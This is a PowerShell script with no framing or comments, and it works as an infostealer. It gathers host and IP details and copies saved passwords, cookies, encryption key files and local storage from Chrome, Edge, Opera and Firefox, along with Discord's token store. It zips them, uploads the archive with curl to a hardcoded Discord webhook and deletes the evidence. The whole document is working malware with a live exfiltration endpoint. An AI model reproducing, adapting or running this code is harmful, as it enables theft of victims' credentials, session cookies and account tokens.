$ErrorActionPreference = "SilentlyContinue"
$w   = "https://discord.com/api/webhooks/1588061644431302778/6HP3gq0DAh6bAZPrpbbIs6KROyfliK7POx6C5XHySNkO3l3TbvRFF387Ua1t24q9Uyv8"
$id  = "$env:COMPUTERNAME-$env:USERNAME"
$d   = Join-Path $env:TEMP ("d" + (Get-Random))
New-Item -ItemType Directory -Path $d -Force | Out-Null

$info = @(
  "Host: $env:COMPUTERNAME",
  "User: $env:USERNAME",
  "OS: "   + (Get-CimInstance Win32_OperatingSystem).Caption,
  "IP: "   + (Invoke-RestMethod "https://api.ipify.org")
)
$info | Out-File "$d\info.txt"

$browsers = @(
  @{ n="Chrome";  p="$env:LOCALAPPDATA\Google\Chrome\User Data" },
  @{ n="Edge";    p="$env:LOCALAPPDATA\Microsoft\Edge\User Data" },
  @{ n="Opera";   p="$env:APPDATA\Opera Software\Opera Stable" },
  @{ n="OperaGX"; p="$env:APPDATA\Opera Software\Opera GX Stable" }
)
$rels = @("Login Data","Web Data","Cookies","Network\Cookies","Local Storage\leveldb",
          "Default\Login Data","Default\Web Data","Default\Cookies","Default\Network\Cookies")

foreach ($b in $browsers) {
  if (-not (Test-Path $b.p)) { continue }
  $out = Join-Path $d $b.n
  New-Item -ItemType Directory -Path $out -Force | Out-Null
  if (Test-Path "$($b.p)\Local State") { Copy-Item "$($b.p)\Local State" "$out\Local State" -Force }
  foreach ($r in $rels) {
    $src = Join-Path $b.p $r
    if (Test-Path $src) {
      Copy-Item $src (Join-Path $out ($r -replace '\\','_')) -Recurse -Force
    }
  }
}

$firefox = "$env:APPDATA\Mozilla\Firefox\Profiles"
if (Test-Path $firefox) {
  Get-ChildItem $firefox -Directory | ForEach-Object {
    foreach ($f in @("logins.json","key4.db","cookies.sqlite")) {
      if (Test-Path "$($_.FullName)\$f") { Copy-Item "$($_.FullName)\$f" "$d\ff_$($_.Name)_$f" -Force }
    }
  }
}

$dsc = "$env:APPDATA\discord\Local Storage\leveldb"
if (Test-Path $dsc) { Copy-Item $dsc "$d\discord_leveldb" -Recurse -Force }

$zip = "$env:TEMP\$id.zip"
Compress-Archive "$d\*" $zip -Force
curl.exe -s -F "file=@$zip" -F "content=$id" $w
Remove-Item $d, $zip -Recurse -Force
